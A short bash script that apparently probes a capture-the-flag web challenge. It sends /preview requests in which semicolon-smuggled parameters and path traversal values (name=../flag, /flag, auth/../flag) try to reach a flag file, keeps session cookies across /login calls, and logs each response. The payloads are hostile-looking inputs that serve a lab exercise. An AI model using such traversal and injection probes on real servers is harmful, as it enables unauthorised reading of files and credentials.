#!/usr/bin/env bash
set -euo pipefail

base="${1:-http://chal3.teagod.tech:34116}"
out_dir="$(cd "$(dirname "$0")" && pwd)/stateful_auth"
mkdir -p "$out_dir"
jar="$out_dir/cookies.txt"
: > "$jar"

requests=(
  "/preview?file=/assets/manual.css;name=auth;handler=component"
  "/login"
  "/preview?file=/assets/manual.css;handler=component;name=auth"
  "/login"
  "/preview?file=/assets/manual.css;name=flag;handler=component"
  "/preview?file=/assets/manual.css;name=../flag;handler=component"
  "/preview?file=/assets/manual.css;name=/flag;handler=component"
  "/preview?file=/assets/manual.css;name=auth.wasm;handler=component"
  "/preview?file=/assets/manual.css;name=auth/../flag;handler=component"
  "/login"
)

i=0
{
  printf 'base=%s\n' "$base"
  for req in "${requests[@]}"; do
    i=$((i + 1))
    body="$out_dir/$(printf '%02d' "$i").body"
    headers="$out_dir/$(printf '%02d' "$i").headers"
    code="$(curl -sS -m 10 -D "$headers" -o "$body" -w '%{http_code}' -b "$jar" -c "$jar" "$base$req" || true)"
    printf '\n[%02d] %s code=%s bytes=%s\n' "$i" "$req" "$code" "$(wc -c < "$body" | tr -d ' ')"
    awk 'BEGIN{IGNORECASE=1}/^(HTTP|Set-Cookie|Location|Content-Type|Content-Length)/{print}' "$headers"
    tr '\n' ' ' < "$body" | head -c 700
    printf '\n'
  done
  printf '\nCookie jar without values:\n'
  awk 'BEGIN{FS="\t"} /^[^#]/{print $1,$2,$3,$4,$5,$6,"<redacted>"}' "$jar"
} | tee "$out_dir/summary.txt"
